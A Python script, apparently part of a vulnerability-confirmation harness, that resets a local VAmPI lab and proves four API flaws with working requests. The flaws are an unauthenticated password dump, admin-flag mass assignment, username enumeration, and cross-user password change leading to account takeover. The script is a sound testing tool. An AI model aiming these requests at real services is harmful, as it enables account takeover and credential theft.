#!/usr/bin/env python3
"""
vampi_confirm.py -- confirm VAmPI's headline API vulns under sinkconfirm's evidence contract,
with vlab's golden-snapshot reset between every candidate.

This bridges the vlab lab (a second target, its own reset system) to the sinkconfirm harness:
it reuses the SAME ConfirmResult honesty invariants (CONFIRMED only on an observed effect with a
PoC; REFUTED only with positive evidence; else INCONCLUSIVE with a blocker) that the Juice Shop
confirmer uses, proving the contract generalizes beyond one app.

Reset model (no systemd in this container): stop gunicorn on :5000 -> restore the golden clean
SQLite DB -> restart -> health-check. This mirrors vlab/environments/vampi/reset.sh semantics.
"""
from __future__ import annotations
import json, os, re, subprocess, sys, time, urllib.request, urllib.error

# reuse the real evidence contract from the sinkconfirm harness
sys.path.insert(0, os.environ.get("SINKCONFIRM_PKG", os.path.join(os.path.dirname(__file__), "..", "sinkconfirm")))
from sinkconfirm.result import ConfirmResult, Evidence, EvidenceStrength  # noqa: E402

RT = os.environ.get("VAMPI_RT", "/home/claude/vlab/runtime/vampi")
GOLDEN = os.environ.get("VAMPI_GOLDEN", "/home/claude/vlab/runtime/vampi-golden.db")
LIVE_DB = f"{RT}/database/database.db"
LOG = os.environ.get("VAMPI_LOG", "/home/claude/vlab/runtime/vampi.log")
BASE = "http://127.0.0.1:5000"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


# ---- tiny candidate shim (ConfirmResult just reads these attrs) --------------
class Cand:
    def __init__(self, cid, label, at, kind="api_vuln", readiness="high"):
        self.id = cid; self.sink_label = label; self.sink_at = at
        self.evidence_kind = kind; self.readiness = readiness


# ---- HTTP helpers ------------------------------------------------------------
def req(method, path, body=None, headers=None, timeout=15):
    h = {"Content-Type": "application/json"}; h.update(headers or {})
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        x = OPENER.open(r, timeout=timeout); raw = x.read().decode()
    except urllib.error.HTTPError as e:
        raw = e.read().decode(); return e.code, _json(raw)
    except Exception:
        # connection refused / reset during a restart window -> let callers retry
        return 0, None
    return x.status, _json(raw)


def _json(s):
    try: return json.loads(s)
    except Exception: return s


# ---- vlab-style golden-snapshot reset (no systemd) ---------------------------
def _listeners(port=5000):
    for cmd in (["lsof", f"-i:{port}", "-sTCP:LISTEN", "-t"], ["fuser", f"{port}/tcp"]):
        try:
            out = subprocess.run(cmd, capture_output=True, text=True, timeout=5).stdout
            pids = re.findall(r"\d+", out)
            if pids: return pids
        except Exception:
            pass
    return []


def reset(timeout=30):
    """Stop gunicorn, restore the golden clean DB, restart, wait for a seeded-healthy VAmPI."""
    t0 = time.time()
    for pid in _listeners():
        try: os.kill(int(pid), 9)
        except Exception: pass
    time.sleep(1)
    import shutil; shutil.copy2(GOLDEN, LIVE_DB)  # atomic clean-state restore
    env = dict(os.environ, vulnerable="1", tokentimetolive="60")
    subprocess.Popen(
        [f"{RT}/.venv/bin/gunicorn", "-w", "1", "-b", "127.0.0.1:5000", "config:vuln_app"],
        cwd=RT, env=env, stdout=open(LOG, "a"), stderr=subprocess.STDOUT,
        start_new_session=True)
    deadline = time.time() + timeout
    while time.time() < deadline:
        st, body = req("GET", "/users/v1")
        if st == 200 and isinstance(body, dict) and any(
                u.get("username") == "name1" for u in body.get("users", [])):
            return {"ok": True, "elapsed_s": round(time.time() - t0, 1)}
        time.sleep(1)
    return {"ok": False, "elapsed_s": round(time.time() - t0, 1)}


def fresh_user(tag):
    import secrets
    u = f"sc_{tag}_{secrets.token_hex(3)}"; pw = "Passw0rd!"
    req("POST", "/users/v1/register", {"username": u, "password": pw, "email": f"{u}@x.com"})
    st, r = req("POST", "/users/v1/login", {"username": u, "password": pw})
    tok = r.get("auth_token") if isinstance(r, dict) else None
    return u, pw, tok


# ---- confirmations (each returns a ConfirmResult) ----------------------------
def c_excessive_data_exposure():
    cand = Cand("VAMPI_edx", "GET /users/v1/_debug", "api_views/users.py:24",
                kind="excessive_data_exposure")
    st, r = req("GET", "/users/v1/_debug")
    users = r.get("users", []) if isinstance(r, dict) else []
    leaked = [u for u in users if "password" in u]
    if st == 200 and leaked:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "excessive_data_exposure", "endpoint": "GET /users/v1/_debug",
                 "observed": {"http_status": st, "users_with_passwords": len(leaked),
                              "sample": {leaked[0]["username"]: leaked[0]["password"]}},
                 "non_destructive": "read-only; endpoint dumps every user record including cleartext passwords"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "cleartext_password_dump",
                      f"GET /users/v1/_debug returned {len(leaked)} user records WITH cleartext passwords "
                      f"(e.g. {leaked[0]['username']}:{leaked[0]['password']}) to an unauthenticated caller.",
                      {"status": st})],
            strategy="vampi/excessive_data_exposure",
            notes="VAmPI debug endpoint exposes all users + passwords unauthenticated.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"/users/v1/_debug returned HTTP {st} without password fields. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="vampi/excessive_data_exposure")


def c_mass_assignment():
    cand = Cand("VAMPI_massassign", "POST /users/v1/register (admin flag)",
                "api_views/users.py:60", kind="mass_assignment")
    import secrets
    u = f"sc_admin_{secrets.token_hex(3)}"
    req("POST", "/users/v1/register", {"username": u, "password": "p", "email": f"{u}@x.com", "admin": True})
    st, r = req("GET", "/users/v1/_debug")
    row = next((x for x in (r.get("users", []) if isinstance(r, dict) else []) if x.get("username") == u), None)
    if row and row.get("admin") is True:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "mass_assignment_privilege_escalation", "endpoint": "POST /users/v1/register",
                 "payload": {"username": u, "admin": True},
                 "observed": {"registered_user": u, "admin_flag": True},
                 "non_destructive": "creates one throwaway user on the lab; golden-snapshot reset wipes it"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "mass_assignment",
                      f"self-registration with 'admin': true produced an account ({u}) whose admin flag is "
                      "true -- the client set a privileged attribute the server should control.",
                      {"user": u})],
            strategy="vampi/mass_assignment",
            notes="VAmPI register honors a client-supplied admin flag -> privilege escalation.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"registered with admin:true but could not observe the admin flag set (row={row}). NOT safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="vampi/mass_assignment")


def c_password_enumeration():
    cand = Cand("VAMPI_userenum", "POST /users/v1/login (distinct errors)",
                "api_views/users.py:101", kind="user_enumeration")
    _, b1 = req("POST", "/users/v1/login", {"username": "name1", "password": "definitely-wrong"})
    _, b2 = req("POST", "/users/v1/login", {"username": "nope_" + os.urandom(3).hex(), "password": "x"})
    m1 = (b1 or {}).get("message", "") if isinstance(b1, dict) else str(b1)
    m2 = (b2 or {}).get("message", "") if isinstance(b2, dict) else str(b2)
    if "not correct" in m1.lower() and "does not exist" in m2.lower():
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "username_enumeration", "endpoint": "POST /users/v1/login",
                 "observed": {"existing_user_msg": m1, "unknown_user_msg": m2},
                 "non_destructive": "two failed logins; nothing changed"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "distinct_auth_errors",
                      f"a wrong password for an existing user returns {m1!r} while an unknown user returns "
                      f"{m2!r} -- the differing responses let an attacker enumerate valid usernames.",
                      {})],
            strategy="vampi/user_enumeration",
            notes="VAmPI login reveals whether a username exists via distinct error messages.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"login error messages did not differ as expected (m1={m1!r}, m2={m2!r}). NOT safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="vampi/user_enumeration")


def c_bfla_password_takeover():
    cand = Cand("VAMPI_bfla_pwchange", "PUT /users/v1/{username}/password (no ownership check)",
                "api_views/users.py:186", kind="broken_function_level_auth")
    _, _, tokA = fresh_user("attacker")
    if not tokA:
        return ConfirmResult.inconclusive(
            cand, blocker="could not obtain an attacker session token.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="vampi/bfla")
    victim = "name2"; newpw = "HACKED_" + os.urandom(3).hex()
    st, _ = req("PUT", f"/users/v1/{victim}/password", {"password": newpw},
                {"Authorization": "Bearer " + tokA})
    st2, r2 = req("POST", "/users/v1/login", {"username": victim, "password": newpw})
    took_over = st2 == 200 and isinstance(r2, dict) and "auth_token" in r2
    if st in (200, 204) and took_over:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "bfla_cross_user_password_change", "endpoint": "PUT /users/v1/{username}/password",
                 "observed": {"change_status": st, "victim": victim, "victim_relogin_status": st2},
                 "non_destructive": "changes a seeded lab user's password; golden-snapshot reset restores it"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "cross_user_password_change",
                      f"an attacker's token changed victim '{victim}'s password via PUT /users/v1/{victim}/password "
                      f"(HTTP {st}); the victim's account then authenticated with the attacker-chosen password "
                      f"(HTTP {st2}). Account takeover via broken function-level authorization.",
                      {"change": st, "relogin": st2})],
            strategy="vampi/bfla_password",
            notes="VAmPI updates the password of the URL-named user, not the token's user -> account takeover.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove cross-user password change (change={st}, relogin={st2}) but could not confirm "
        "takeover. NOT proven safe.", strength=EvidenceStrength.STRONG_STATIC, strategy="vampi/bfla_password")


CANDIDATES = [c_excessive_data_exposure, c_mass_assignment, c_password_enumeration, c_bfla_password_takeover]


def main():
    out = []
    print(f"NOTE: VAmPI target {BASE}; reset = vlab golden-snapshot restore (no systemd)", file=sys.stderr)
    for fn in CANDIDATES:
        info = reset()
        r = fn()
        r.provenance = {"target": "vampi", "reset": info, "reset_model": "vlab golden-snapshot (stop/restore/start)"}
        r.validate()
        out.append(r)
        print(f"  [reset ok={info['ok']} {info['elapsed_s']}s] "
              f"[{r.verdict.value:12}] {r.headline_strength.value:13} {r.candidate_id:22} <- {r.strategy}",
              file=sys.stderr)
    with open(os.environ.get("VAMPI_OUT", "/home/claude/vlab/runtime/vampi_results.jsonl"), "w") as fh:
        for r in out:
            fh.write(json.dumps(r.to_dict()) + "\n")
    import collections
    tally = collections.Counter(r.verdict.value for r in out)
    print("\n=== VAmPI SUMMARY ===", dict(tally), file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
